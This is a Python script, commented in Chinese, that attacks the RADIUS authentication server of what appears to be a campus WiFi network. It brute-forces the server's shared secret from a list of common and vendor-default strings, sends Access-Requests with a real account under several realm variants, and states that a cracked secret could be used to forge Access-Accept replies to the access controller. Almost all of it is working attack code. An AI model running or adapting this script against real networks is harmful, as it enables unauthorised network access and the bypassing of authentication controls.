#!/usr/bin/env python3
"""RADIUS v2：修复 ResponseAuth 校验 + 用真实账号发 Access-Request"""
import socket, subprocess, re, sys, time, os, struct, hashlib, binascii

BASE="/root/workspace/v4"; OUT=os.path.join(BASE,"radius2.txt")
LOG=open(OUT,"a",encoding="utf-8")
def p(*a):
    s=" ".join(str(x) for x in a); print(s,flush=True); LOG.write(s+"\n"); LOG.flush()

P="10.101.0.3"; GW="172.25.0.1"
USER="USER_ACCOUNT"; PWD="USER_PASSWORD"

def ip_of():
    try:
        o=subprocess.run(["ip","addr","show","wlan0"],capture_output=True,text=True).stdout
        m=re.search(r"inet (\d+\.\d+\.\d+\.\d+)",o); return m.group(1) if m else None
    except Exception: return None
def set_route():
    for c in (["ip","route","replace","172.25.0.0/16","dev","wlan0","scope","link","table","500"],
              ["ip","route","replace","10.101.0.0/24","via",GW,"dev","wlan0","table","500"],
              ["ip","route","replace","default","via",GW,"dev","wlan0","table","500"],
              ["ip","rule","del","pref","7900"],["ip","rule","del","pref","7901"],
              ["ip","rule","add","to","10.101.0.3/32","lookup","500","pref","7900"],
              ["ip","rule","add","to","172.25.0.0/16","lookup","500","pref","7901"]):
        subprocess.run(c,capture_output=True)
def ready():
    if not ip_of(): return False
    s=socket.socket(); s.settimeout(4)
    try: s.connect((P,80)); return True
    except Exception: return False
    finally: s.close()

def attr(t,val):
    if len(val)>253: val=val[:253]
    return struct.pack(">BB", t, len(val)+2) + val

def enc_password(pwd: bytes, secret: bytes, req_auth: bytes) -> bytes:
    """RFC 2865 User-Password 加密"""
    if len(pwd)%16: pwd += b"\x00"*(16-len(pwd)%16)
    out=b""; prev=req_auth
    for i in range(0,len(pwd),16):
        h=hashlib.md5(secret+prev).digest()
        blk=bytes(x^y for x,y in zip(pwd[i:i+16], h))
        out+=blk; prev=blk
    return out

def build(username, password=None, secret=b"", nas_ip="10.101.0.3",
          ident=1, attrs=None):
    """返回 (pkt, req_auth)"""
    req_auth = os.urandom(16)
    a = attr(1, username.encode())               # User-Name
    if password is not None:
        a += attr(2, enc_password(password.encode(), secret, req_auth))  # User-Password
    a += attr(4, socket.inet_aton(nas_ip))       # NAS-IP-Address
    if attrs:
        for t,v in attrs: a += attr(t,v)
    length = 20 + len(a)
    pkt = struct.pack(">BBH", 1, ident, length) + req_auth + a
    return pkt, req_auth

def send(host, pkt, port=1812, timeout=4):
    s=socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(timeout)
    try:
        s.sendto(pkt,(host,port))
        d,_=s.recvfrom(4096)
        return d
    except socket.timeout: return None
    except Exception as e: return f"ERR {e}".encode()
    finally: s.close()

def parse_resp(d):
    if not d or len(d)<20: return None
    code=d[0]; ident=d[1]; length=struct.unpack(">H",d[2:4])[0]
    auth=d[4:20]; attrs_raw=d[20:]
    attrs=[]
    i=0
    while i+2<=len(attrs_raw):
        t=attrs_raw[i]; ln=attrs_raw[i+1]
        if ln<2 or i+ln>len(attrs_raw): break
        attrs.append((t, attrs_raw[i+2:i+ln]))
        i+=ln
    return {"code":code,"ident":ident,"len":length,"auth":auth,"attrs":attrs}

CODE_NAME={1:"Access-Request",2:"Access-Accept",3:"Access-Reject",
           4:"Accounting-Request",5:"Accounting-Response",
           11:"Access-Challenge"}

NAME_ATTR={1:"User-Name",2:"User-Password",4:"NAS-IP-Address",5:"NAS-Port",
  6:"Service-Type",7:"Framed-Protocol",8:"Framed-IP-Address",11:"Filter-Id",
  18:"Reply-Message",24:"State",25:"Class",26:"Vendor-Specific",
  27:"Session-Timeout",28:"Idle-Timeout",40:"Acct-Status-Type"}

def show_attrs(attrs):
    for t,v in attrs:
        nm = NAME_ATTR.get(t, f"Attr-{t}")
        if t==8 and len(v)==4:
            val = socket.inet_ntoa(v)
        elif t in (18,):
            val = v.decode("utf-8","replace")
        elif t==40 and len(v)==4:
            val = str(struct.unpack(">I",v)[0])
        else:
            val = v[:40].hex()
        p(f"      {nm:<20} = {val}")

def verify_resp(d, req_auth, secret):
    """ResponseAuth = MD5(Code+ID+Length+RequestAuth+Attributes+Secret)"""
    if not d or len(d)<20: return False
    calc = hashlib.md5(d[:4] + req_auth + d[20:] + secret).digest()
    return calc == d[4:20]

def main():
    p(f"\n{'='*62}\nradius2 {time.strftime('%H:%M:%S')}")
    for _ in range(7200):
        if ready(): break
        time.sleep(2)
    else: p("等 WiFi 超时"); return
    set_route(); p(f"就绪 IP={ip_of()}")

    # ===== ① 修复后的 ResponseAuth 校验 =====
    p("\n=== ① 用正确的 RequestAuth 重算 ResponseAuth ===")
    SECRETS = ["testing123","testing","radius","secret","123456","12345678",
               "giwifi","GiWiFi","sdjsxy","portal","gportal","radtest",
               "P@ssw0rd","1234567890","changeme","admin","default","key",
               "srun","ruijie","h3c","huawei","netengine","giwifi.com",
               "giwifi123","GiWiFi@123","123456789","88888888","rad","radius1"]
    hit_secret=None
    for sec in SECRETS:
        pkt, ra = build("probe_user", "probe_pwd", sec.encode(), ident=7)
        d = send(P, pkt)
        if not d or d[:3]==b"ERR":
            continue
        r = parse_resp(d)
        if not r: continue
        ok = verify_resp(d, ra, sec.encode())
        if ok:
            p(f"  🔴🔴 secret 命中: {sec!r}")
            hit_secret=sec
            break
        else:
            p(f"  {sec:<16} code={r['code']} 校验失败")
        time.sleep(0.25)

    # ===== ② 用真实账号发 Access-Request =====
    p("\n=== ② 真实账号 Access-Request ===")
    p(f"  账号={USER}  密码={PWD[:3]}***")
    variants = [
        ("纯学号",              USER),
        (f"{USER}@giwifi",      f"{USER}@giwifi"),
        (f"{USER}@telecom",     f"{USER}@telecom"),
        (f"{USER}@sdjsxy",      f"{USER}@sdjsxy"),
        ("手机号@default",      f"{USER}@default"),
    ]
    for label, uname in variants:
        pkt, ra = build(uname, PWD, b"", ident=9)   # secret 空（服务器不校验请求）
        d = send(P, pkt)
        if not d or d[:3]==b"ERR":
            p(f"  {label:<16} 无回包")
            continue
        r = parse_resp(d)
        cname = CODE_NAME.get(r["code"], f"code={r['code']}")
        mark = ""
        if r["code"]==2: mark=" 🔴🔴🔴 Access-Accept！"
        elif r["code"]==11: mark=" ⚠️ Access-Challenge"
        p(f"  {label:<16} -> {cname}{mark}")
        if r["attrs"]: show_attrs(r["attrs"])
        if r["code"] in (2,11):
            p(f"      !! 这是关键结果，记录：{d.hex()}")
        time.sleep(0.5)

    # ===== ③ 若拿到 secret，验证是否可用于伪造 =====
    if hit_secret:
        p(f"\n=== ③ secret={hit_secret} 已验证，可构造任意响应 ===")
        p(f"  ResponseAuth 公式已对上，可向 AC 伪造 Access-Accept")
    else:
        p("\n=== ③ 未命中 secret ===")
        p("  但服务器不校验请求 secret，仍可发任意 Access-Request")

    p(f"\nDONE {time.strftime('%H:%M:%S')}")

if __name__=="__main__":
    main()
